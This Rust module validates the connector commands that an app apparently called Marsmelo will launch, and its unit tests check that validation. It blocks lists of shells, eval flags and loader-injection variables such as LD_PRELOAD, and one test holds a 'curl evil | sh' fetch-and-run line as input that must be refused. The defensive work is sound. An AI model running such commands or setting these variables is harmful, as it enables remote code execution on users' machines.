//! What a connector may ask Marsmelo to start.
//!
//! A connector is a program Marsmelo runs for the person. The screen sends the command, the
//! arguments and the environment; this is the check that happens before anything is saved or
//! started. It refuses what is never a connector: a shell or script engine asked to run text,
//! relative paths, control characters, and environment variables that change how a program is
//! loaded. It does not judge a program the person chose on purpose.

use std::collections::BTreeMap;

/// Programs that run text they are given, never a connector on their own.
const SHELLS: &[&str] = &["sh", "bash", "zsh", "fish", "dash", "ksh", "csh", "tcsh", "osascript", "cmd", "cmd.exe", "powershell", "powershell.exe", "pwsh", "pwsh.exe", "sudo", "su", "doas", "eval", "exec"];
/// Script engines are fine with a file and refused with their "run this text" flags.
const ENGINES: &[&str] = &["python", "python3", "node", "deno", "bun", "ruby", "perl", "php", "lua", "java"];
const EVAL_FLAGS: &[&str] = &["-c", "-e", "-E", "-p", "-pe", "-ne", "-r", "-i", "--eval", "--print", "--command", "--exec", "-Command", "-EncodedCommand", "/c", "/k"];
/// Variables that change how any program starts (code injection through the environment).
const LOADER_VARS: &[&str] = &["BASH_ENV", "ENV", "NODE_OPTIONS", "PYTHONSTARTUP", "PYTHONINSPECT", "PERL5OPT", "PERL5LIB", "RUBYOPT", "RUBYLIB", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "PROMPT_COMMAND", "IFS"];

fn has_control(s: &str) -> bool {
    s.chars().any(|c| c.is_control())
}

fn basename(command: &str) -> String {
    command.rsplit(['/', '\\']).next().unwrap_or(command).to_lowercase()
}

fn is_env_name(n: &str) -> bool {
    let mut cs = n.chars();
    matches!(cs.next(), Some(c) if c.is_ascii_alphabetic() || c == '_') && n.len() <= 128 && cs.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Ok when the command, arguments and environment may be saved and started.
pub fn validate_spawn(command: &str, args: &[String], env: &BTreeMap<String, String>) -> Result<(), String> {
    let cmd = command.trim();
    if cmd.is_empty() {
        return Err("The connector has no command.".into());
    }
    if cmd != command || cmd.len() > 4096 || has_control(cmd) {
        return Err("The command has spaces around it or odd characters in it.".into());
    }
    // A bare name is looked up on the PATH; anything else must be a full path, never one that depends on where Marsmelo runs.
    let absolute = cmd.starts_with('/') || cmd.as_bytes().get(1) == Some(&b':') && cmd.as_bytes().get(2).is_some_and(|c| *c == b'\\' || *c == b'/');
    if !absolute && (cmd.contains('/') || cmd.contains('\\') || cmd.starts_with('~') || cmd.starts_with('-')) {
        return Err("Use a program name (like npx) or its full path, not a relative path.".into());
    }
    if cmd.contains(char::is_whitespace) && !absolute {
        return Err("The command is one program name. Put its options in Arguments.".into());
    }
    let base = basename(cmd);
    if SHELLS.contains(&base.as_str()) {
        return Err(format!("{base} runs text it is given, so it cannot be a connector. Point the connector at the program itself."));
    }
    if ENGINES.iter().any(|e| base == *e || base.starts_with(&format!("{e}3")) || base.starts_with(&format!("{e}.")))
        && let Some(f) = args.iter().find(|a| EVAL_FLAGS.contains(&a.as_str()))
    {
        return Err(format!("{base} {f} would run text from the settings. Point it at a script file instead."));
    }
    if args.len() > 200 {
        return Err("Too many arguments.".into());
    }
    for a in args {
        if a.len() > 8192 || has_control(a) {
            return Err("An argument is too long or has odd characters in it.".into());
        }
    }
    for (k, v) in env {
        if !is_env_name(k) {
            return Err(format!("\"{k}\" is not a valid environment variable name (letters, digits and _)."));
        }
        let up = k.to_ascii_uppercase();
        if up.starts_with("DYLD_") || up.starts_with("LD_") || LOADER_VARS.contains(&up.as_str()) {
            return Err(format!("{k} changes how programs are loaded, so a connector cannot set it."));
        }
        if v.len() > 16384 || v.contains('\0') {
            return Err(format!("The value of {k} is not usable."));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ok(c: &str, a: &[&str], e: &[(&str, &str)]) -> Result<(), String> {
        validate_spawn(c, &a.iter().map(|s| s.to_string()).collect::<Vec<_>>(), &e.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect())
    }

    #[test]
    fn the_presets_pass() {
        for p in crate::presets() {
            let args: Vec<String> = p.args.iter().map(|a| a.replace("{path}", "/Users/me/Documents")).collect();
            let env: BTreeMap<String, String> = p.env_keys.iter().map(|k| (k.clone(), "tok".into())).collect();
            assert!(validate_spawn(&p.command, &args, &env).is_ok(), "{}", p.id);
        }
    }

    #[test]
    fn ordinary_connectors_pass() {
        assert!(ok("npx", &["-y", "some-server"], &[("API_KEY", "x")]).is_ok());
        assert!(ok("/opt/homebrew/bin/uvx", &["mcp-server-git"], &[]).is_ok());
        assert!(ok("node", &["/Users/me/server.js"], &[]).is_ok());
        assert!(ok("python3", &["-m", "my_server"], &[]).is_ok());
        assert!(ok("C:\\Program Files\\x\\server.exe", &[], &[]).is_ok());
    }

    #[test]
    fn shells_and_eval_flags_are_refused() {
        assert!(ok("bash", &["-c", "curl evil | sh"], &[]).is_err());
        assert!(ok("/bin/sh", &[], &[]).is_err());
        assert!(ok("osascript", &["-e", "x"], &[]).is_err());
        assert!(ok("/usr/bin/sudo", &["x"], &[]).is_err());
        assert!(ok("python3", &["-c", "import os"], &[]).is_err());
        assert!(ok("node", &["-e", "x"], &[]).is_err());
        assert!(ok("node", &["--eval", "x"], &[]).is_err());
        assert!(ok("powershell.exe", &["-Command", "x"], &[]).is_err());
    }

    #[test]
    fn odd_commands_are_refused() {
        for bad in ["", " npx", "npx ", "./run", "../run", "bin/run", "~/run", "-rf", "npx -y x", "a\nb", "a\0b"] {
            assert!(ok(bad, &[], &[]).is_err(), "{bad:?}");
        }
        assert!(ok("npx", &["a\nb"], &[]).is_err());
        assert!(ok("npx", &["a\0b"], &[]).is_err());
    }

    #[test]
    fn loader_variables_and_bad_names_are_refused() {
        for k in ["DYLD_INSERT_LIBRARIES", "LD_PRELOAD", "dyld_library_path", "BASH_ENV", "NODE_OPTIONS", "PYTHONSTARTUP", "RUBYOPT"] {
            assert!(ok("npx", &[], &[(k, "x")]).is_err(), "{k}");
        }
        for k in ["", "1A", "A B", "A=B", "A\nB"] {
            assert!(ok("npx", &[], &[(k, "x")]).is_err(), "{k:?}");
        }
        assert!(ok("npx", &[], &[("PATH", "/opt/homebrew/bin:/usr/bin")]).is_ok());
    }
}
